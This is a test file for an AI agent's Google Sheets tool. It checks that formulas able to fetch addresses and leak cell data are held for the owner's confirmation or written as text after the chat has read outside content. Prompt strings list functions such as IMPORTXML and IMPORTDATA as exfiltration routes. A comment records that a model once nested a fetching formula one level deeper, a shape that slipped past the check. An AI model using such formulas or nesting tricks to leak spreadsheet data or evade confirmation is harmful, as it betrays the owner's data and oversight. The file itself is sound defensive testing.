    const result = await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: { updateCells: {} } as unknown as unknown[] }, a);
    expect(result).toBe('Error: "format_requests" must be an array of batchUpdate requests.');
    expect(a.promptUser).not.toHaveBeenCalled();
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('asks as always, before any content from outside, even for a request that writes a formula', async () => {
    const a = agent('none', 'confirm');
    mockFetch.mockResolvedValueOnce(APPLIED);
    await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [FORMULA_CELLS] }, a);
    expect(flattenPrompt(asked(a).prompt)).toBe(PLAIN_FORMAT_QUESTION);
    expect(sentRequests()).toEqual([FORMULA_CELLS]);
  });

  it.each(['sawExternalContentTool', 'conversationSawUntrusted'] as const)('counts content from outside by %s as well', async (taint) => {
    const a = agent(taint, 'cancel');
    await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [FORMULA_CELLS] }, a);
    expect(flattenPrompt(asked(a).prompt)).toContain(NOTE_ONE);
  });

  it('refuses in a run nobody watches, and sends nothing', async () => {
    const result = await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [FORMULA_CELLS] }, agent('sawUntrustedData'));
    expect(result).toContain('requires user confirmation');
    expect(mockFetch).not.toHaveBeenCalled();
  });
});

describe('google_sheets after content from outside the chat, asked in German', () => {
  beforeEach(() => { vi.clearAllMocks(); });

  /** As `agent`, on an instance whose questions are German. */
  function agentDe(answer: string): IAgent {
    return { ...agent('sawUntrustedData', answer), dialogLanguage: 'de' } as IAgent;
  }

  const HEAD_DE = (n: string): string => `Dieser Chat hat Inhalt von aussen gelesen, etwa eine Webseite, eine E-Mail oder eine Datei. ${n}, und Google führt eine Formel beim Schreiben aus.`;
  const FETCHES_DE = 'Eine Formel kann Google eine Adresse abrufen lassen und dabei Daten aus der Tabelle mitschicken. IMPORTXML, IMPORTHTML, IMPORTDATA, IMPORTFEED, IMPORTRANGE und IMAGE sind Beispiele; andere Funktionen können das auch. Die Adresse muss nicht ausgeschrieben sein: Eine Formel kann sie aus anderen Zellen zusammensetzen.';
  const HIDDEN_DE = '„Als Formeln schreiben“ steht nur zur Wahl, wenn hier jede Formel gezeigt wird. Willst du sie als Formeln schreiben, bitte im Chat darum, höchstens 5 auf einmal zu schreiben.';

  it('asks about formulas in German, the formulas and their cells as they are', async () => {
    const a = agentDe('cancel');
    await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!B2:C3', values: [['Name', FETCHING], ['=B2', 'Bob']] }, a);
    expect(flattenPrompt(asked(a).prompt)).toBe([
      'Bereich „Sheet1!B2:C3“ in Tabelle Sid_0123456789 überschreiben? Die Daten dort werden ersetzt.',
      '',
      `${HEAD_DE('2 dieser Zellen beginnen wie eine Formel')} ${FETCHES_DE}`,
      `C2: ${FETCHING}`,
      'B3: =B2',
    ].join('\n'));
  });

  it('says "1 dieser Zellen beginnt" for one cell', async () => {
    const a = agentDe('cancel');
    await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'A1', values: [['=B2']] }, a);
    expect(flattenPrompt(asked(a).prompt).split('\n')[2]).toBe(`${HEAD_DE('1 dieser Zellen beginnt wie eine Formel')} ${FETCHES_DE}`);
  });

  it('counts the rest in German and names the button it leaves out by its German label', async () => {
    const a = agentDe('cancel');
    await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'A1', values: [['=1', '=2', '=3', '=4', '=5', '=6', '=7']] }, a);
    expect(flattenPrompt(asked(a).prompt).split('\n').slice(-2)).toEqual(['und 2 weitere', HIDDEN_DE]);
    // The options are the keys, in every language; the page words them.
    expect(asked(a).options).toEqual(['as-text', 'cancel']);
    expect(HIDDEN_DE).toContain(`höchstens ${FORMULAS_SHOWN} auf einmal`);
  });

  it('names a cell by its place in German when the range names no first cell', async () => {
    const a = agentDe('cancel');
    await createSheetsTool(auth).handler({ action: 'append', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1', values: [['x', '=B2']] }, a);
    expect(flattenPrompt(asked(a).prompt).split('\n').at(-1)).toBe('1. neue Zeile, 2. Wert: =B2');
    const b = agentDe('cancel');
    await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1', values: [['=B2']] }, b);
    expect(flattenPrompt(asked(b).prompt).split('\n').at(-1)).toBe('1. Zeile, 1. Wert: =B2');
  });

  it('writes as text on the same key as in English', async () => {
    mockFetch.mockResolvedValueOnce(WRITTEN);
    await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!B2:C3', values: [['Name', FETCHING]] }, agentDe('as-text'));
    expect(sentValues()).toEqual([['Name', `'${FETCHING}`]]);
  });

  it('writes the formulas as they are on "as-formulas", as in English', async () => {
    mockFetch.mockResolvedValueOnce(WRITTEN);
    const a = agentDe('as-formulas');
    await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!B2:C3', values: [['Name', FETCHING]] }, a);
    // Asked, with the option offered: the formula went out because of the answer.
    expect(asked(a).options).toEqual(['as-text', 'as-formulas', 'cancel']);
    expect(sentValues()).toEqual([['Name', FETCHING]]);
  });

  it('refuses a format batch too large to show in English, the same words as for an English question', async () => {
    const range = { sheetId: 0, startRowIndex: 0, endRowIndex: 1 };
    const cells = { updateCells: { range, rows: [{ values: [{ userEnteredValue: { formulaValue: FETCHING } }] }], fields: 'userEnteredValue' } };
    const batch = { action: 'format' as const, spreadsheet_id: 'Sid_0123456789', format_requests: Array.from({ length: FORMAT_REQUESTS_SHOWN + 1 }, () => cells) };
    const de = await createSheetsTool(auth).handler(batch, agentDe('confirm'));
    const en = await createSheetsTool(auth).handler(batch, agent('sawUntrustedData', 'confirm'));
    expect(de).toBe(en);
    expect(de).toMatch(/^Error: this chat has read content from outside lynox, so a "format" call must show the owner/);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('asks about a format batch in German, the requests as they are', async () => {
    const a = agentDe('cancel');
    const range = { sheetId: 0, startRowIndex: 0, endRowIndex: 1 };
    const borders = { updateBorders: { range, top: { style: 'SOLID' } } };
    const cells = { updateCells: { range, rows: [{ values: [{ userEnteredValue: { formulaValue: FETCHING } }] }], fields: 'userEnteredValue' } };
    await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [borders, cells, 'odd'] }, a);
    expect(flattenPrompt(asked(a).prompt)).toBe([
      'Tabelle Sid_0123456789 formatieren? Formatierungen können Zellen und Blätter löschen oder überschreiben.',
      '',
      `Dieser Chat hat Inhalt von aussen gelesen, etwa eine Webseite, eine E-Mail oder eine Datei. 2 dieser Anfragen können Zellinhalt oder eine Regel schreiben oder ändern, was jemand in einer Zelle oder einem Blatt sieht, etwa ein Zahlenformat, einen Link, die Schreibrichtung oder ausgeblendete Zeilen. Inhalt und Regeln können eine Formel enthalten, die Google bei sich ausführt. ${FETCHES_DE} Diese 2 Anfragen stehen hier vollständig:`,
      `updateCells: ${JSON.stringify(cells.updateCells)}`,
      'Anfrage: "odd"',
      'und 1 Formatierungsanfrage, die keinen Zellinhalt schreibt',
    ].join('\n'));
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('says the one-request forms in German', async () => {
    const a = agentDe('cancel');
    const range = { sheetId: 0, startRowIndex: 0, endRowIndex: 1 };
    const b1 = { updateBorders: { range, top: { style: 'SOLID' } } };
    const b2 = { mergeCells: { range, mergeType: 'MERGE_ALL' } };
    await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [b1, b2, 'odd'] }, a);
    const text = flattenPrompt(asked(a).prompt);
    expect(text).toContain('1 dieser Anfragen kann Zellinhalt oder eine Regel schreiben');
    expect(text).toContain('Die Anfrage steht hier vollständig:');
    expect(text.split('\n').at(-1)).toBe('und 2 Formatierungsanfragen, die keinen Zellinhalt schreiben');
  });
});

describe('google_sheets for someone the owner let in, after content from outside the chat', () => {
  beforeEach(() => { vi.clearAllMocks(); });

  const MANDATE: RequestPrincipal = { kind: 'mandate', email: 'helper@example.org', mandateId: 'TEST-MANDATE-1' };
  const ONLY_OWNER = '“Write as formulas” is not offered here: after content from outside, only the owner of this instance can have formulas written. If they should be formulas, ask the owner.';
  const write = { action: 'write' as const, spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!B2:C3', values: [['Name', FETCHING], ['=B2', 'Bob']] };
  const append = { action: 'append' as const, spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!A:B', values: [['Carol', FETCHING]] };
  const RANGE = { sheetId: 0, startRowIndex: 0, endRowIndex: 1 };
  const BORDERS = { updateBorders: { range: RANGE, top: { style: 'SOLID' } } };
  const FORMULA_CELLS = { updateCells: { range: RANGE, rows: [{ values: [{ userEnteredValue: { formulaValue: FETCHING } }] }], fields: 'userEnteredValue' } };
  const APPLIED = { ok: true, json: async () => ({ replies: [{}] }) };

  it('offers only text and not writing, says why, and marks the question as the text-only one', async () => {
    const a = agent('sawUntrustedData', 'cancel', MANDATE);
    await createSheetsTool(auth).handler(write, a);
    expect(asked(a).options).toEqual(['as-text', 'cancel']);
    expect(asked(a).consent).toBe('formula-text');
    const lines = flattenPrompt(asked(a).prompt).split('\n');
    expect(lines.slice(-3)).toEqual([`C2: ${FETCHING}`, 'B3: =B2', ONLY_OWNER]);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('writes a write\'s formula cells as text on "as-text"', async () => {
    mockFetch.mockResolvedValueOnce(WRITTEN);
    await createSheetsTool(auth).handler(write, agent('sawUntrustedData', 'as-text', MANDATE));
    expect(sentValues()).toEqual([['Name', `'${FETCHING}`], ["'=B2", 'Bob']]);
  });

  it('writes an append\'s formula cells as text on "as-text"', async () => {
    mockFetch.mockResolvedValueOnce(APPENDED);
    await createSheetsTool(auth).handler(append, agent('sawUntrustedData', 'as-text', MANDATE));
    expect(sentValues()).toEqual([['Carol', `'${FETCHING}`]]);
  });

  it.each([['write', write], ['append', append]] as const)('writes nothing for a forged "as-formulas" to a %s', async (_name, call) => {
    const result = await createSheetsTool(auth).handler(call, agent('sawUntrustedData', 'as-formulas', MANDATE));
    expect(result).toBe(UNRECOGNISED);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('counts more than it shows without the owner\'s advice to split, since splitting would not help', async () => {
    const a = agent('sawUntrustedData', 'cancel', MANDATE);
    await createSheetsTool(auth).handler({ ...write, values: Array.from({ length: FORMULAS_SHOWN + 1 }, () => ['=A1']) }, a);
    expect(flattenPrompt(asked(a).prompt).split('\n').slice(-2)).toEqual(['and 1 more', ONLY_OWNER]);
    expect(flattenPrompt(asked(a).prompt)).not.toContain(HIDDEN);
    expect(asked(a).options).toEqual(['as-text', 'cancel']);
  });

  it('treats an agent that names no principal as someone other than the owner', async () => {
    const a = agent('sawUntrustedData', 'as-formulas', null);
    const result = await createSheetsTool(auth).handler(write, a);
    expect(asked(a).options).toEqual(['as-text', 'cancel']);
    expect(result).toBe(UNRECOGNISED);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('refuses a format call with a request that writes cell content, without asking or sending', async () => {
    const a = agent('sawUntrustedData', 'confirm', MANDATE);
    const result = await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [BORDERS, FORMULA_CELLS] }, a);
    expect(result).toBe(MANDATE_FORMAT_REFUSAL);
    expect(a.promptUser).not.toHaveBeenCalled();
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('refuses more content-writing requests than a question shows with its own text, not with advice to split', async () => {
    const a = agent('sawUntrustedData', 'confirm', MANDATE);
    const result = await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: Array.from({ length: FORMAT_REQUESTS_SHOWN + 1 }, () => FORMULA_CELLS) }, a);
    expect(result).toBe(MANDATE_FORMAT_REFUSAL);
    expect(a.promptUser).not.toHaveBeenCalled();
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('asks a pure formatting call as always and sends it', async () => {
    const a = agent('sawUntrustedData', 'confirm', MANDATE);
    mockFetch.mockResolvedValueOnce(APPLIED);
    await createSheetsTool(auth).handler({ action: 'format', spreadsheet_id: 'Sid_0123456789', format_requests: [BORDERS] }, a);
    expect(a.promptUser).toHaveBeenCalledTimes(1);
    expect(asked(a).options).toEqual(['confirm', 'cancel']);
    expect(mockFetch).toHaveBeenCalledTimes(1);
    expect(JSON.parse((mockFetch.mock.calls[0]![1] as { body: string }).body)).toEqual({ requests: [BORDERS] });
  });

  it('asks as always before any content from outside: the question guards against content from outside, not against the person', async () => {
    const a = agent('none', 'confirm', MANDATE);
    mockFetch.mockResolvedValueOnce(WRITTEN);
    await createSheetsTool(auth).handler(write, a);
    expect(asked(a).options).toEqual(['confirm', 'cancel']);
    expect(sentValues()).toEqual(write.values);
  });

  it('says why in German', async () => {
    const a = { ...agent('sawUntrustedData', 'cancel', MANDATE), dialogLanguage: 'de' } as IAgent;
    await createSheetsTool(auth).handler(write, a);
    expect(flattenPrompt(asked(a).prompt).split('\n').at(-1)).toBe('„Als Formeln schreiben“ steht hier nicht zur Wahl: Nach Inhalt von aussen kann nur der Inhaber dieser Instanz Formeln schreiben lassen. Sollen es Formeln sein, bitte ihn darum.');
  });
});

describe('the trail target of a Sheets write (ToolEntry.outwardWriteTarget)', () => {
  const target = (input: Record<string, unknown>): string | null => createSheetsTool(() => null).outwardWriteTarget!(input as never);

  it('names the spreadsheet and the range of a write and an append, never a value', () => {
    expect(target({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!B2:C3', values: [['secret-cell', FETCHING]] })).toBe('spreadsheet=Sid_0123456789 range=Sheet1!B2:C3');
    expect(target({ action: 'append', spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!A:B', values: [['secret-cell']] })).toBe('spreadsheet=Sid_0123456789 range=Sheet1!A:B');
  });

  it('names the spreadsheet of a format call, never a request', () => {
    expect(target({ action: 'format', spreadsheet_id: 'Sid_0123456789', range: 'ignored', format_requests: [{ updateCells: { rows: [{ values: [{ userEnteredValue: { stringValue: 'secret-cell' } }] }] } }] })).toBe('spreadsheet=Sid_0123456789');
  });

  it('names nothing for a read, a create, or a write without a spreadsheet', () => {
    expect(target({ action: 'read', spreadsheet_id: 'Sid_0123456789', range: 'A1' })).toBeNull();
    expect(target({ action: 'create', title: 'Budget' })).toBeNull();
    expect(target({ action: 'write', values: [['x']] })).toBeNull();
  });
});

/**
 * The formula question reads `values` as rows of cells, two levels and no deeper. A model was
 * measured writing a fetching formula one level deeper (`[[["…","=IMPORTDATA(…)"]]]`), so any
 * other shape is refused before anything is asked or sent.
 */
describe('values that are not rows of cells', () => {
  beforeEach(() => { vi.clearAllMocks(); });

  /** One row of one cell. */
  const oneCell = (cell: unknown): unknown[][] => Array.of([cell]);

  it.each([
    ['a text', oneCell('a')], ['a number', oneCell(30)], ['true', oneCell(true)], ['false', oneCell(false)], ['null', oneCell(null)],
    ['an empty row', [[]]], ['no rows', []], ['rows of different length', [['a', 'b'], ['c']]],
  ])('takes %s as a cell or shape', (_what, values) => {
    expect(valuesShapeProblem(values)).toBeUndefined();
  });

  it.each([
    ['a list in a cell', [[['a', '=1+1']]], 'the 1st row, 1st value is a list'],
    ['a list in a later cell', [['a', 'b'], ['c', ['=1+1']]], 'the 2nd row, 2nd value is a list'],
    ['an object in a cell', [[{ formula: '=1+1' }]], 'the 1st row, 1st value is an object'],
    ['a row that is a text', ['=1+1'], 'its entry 1 is not one'],
    ['a row that is an object', [{ a: '=1+1' }], 'its entry 1 is not one'],
    ['values that are a text', '=1+1', 'must be an array of rows'],
    ['values that are an object', { a: [['=1+1']] }, 'must be an array of rows'],
  ])('refuses %s, saying where', (_what, values, where) => {
    const problem = valuesShapeProblem(values);
    expect(problem).toContain(where);
    expect(problem).toContain('[["Name","Age"],["Alice",30]]');
  });

  const nested = [[['2026-12-04', FETCHING]]];

  it.each([
    ['write', { action: 'write' as const, spreadsheet_id: 'Sid_0123456789', range: 'Sheet1!B2:C3', values: nested }],
    ['append', { action: 'append' as const, spreadsheet_id: 'Sid_0123456789', range: 'Log!A1', values: nested }],
  ])('refuses a formula one level deeper in a %s after outside content, before asking and before sending', async (_action, input) => {
    const a = agent('sawUntrustedData', 'as-formulas');
    const result = await createSheetsTool(auth).handler(input as never, a);
    expect(result).toBe('Error: Each cell in "values" must be a text, a number, true, false or null; the 1st row, 1st value is a list. Send rows of cells, e.g. [["Name","Age"],["Alice",30]].');
    expect(a.promptUser).not.toHaveBeenCalled();
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('refuses the same shape before any outside content too, and for anyone the owner let in', async () => {
    const before = agent('none', 'confirm');
    expect(await createSheetsTool(auth).handler({ action: 'append', spreadsheet_id: 'Sid_0123456789', range: 'A1', values: nested } as never, before)).toMatch(/^Error: Each cell/);
    const helper = agent('sawUntrustedData', 'as-text', null);
    expect(await createSheetsTool(auth).handler({ action: 'write', spreadsheet_id: 'Sid_0123456789', range: 'A1', values: nested } as never, helper)).toMatch(/^Error: Each cell/);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('still asks and writes rows of text, number, true, false and empty cells', async () => {
    const a = agent('sawUntrustedData', 'as-text');
    mockFetch.mockResolvedValueOnce(APPENDED);
    const values = [['Name', 30, true, false, null, FETCHING]];
    const result = await createSheetsTool(auth).handler({ action: 'append', spreadsheet_id: 'Sid_0123456789', range: 'Log!A1', values }, a);
    expect(result).toContain('appended');
    expect(asked(a).consent).toBe('formula');
    expect(sentValues()).toEqual([['Name', 30, true, false, null, `'${FETCHING}`]]);
  });
});
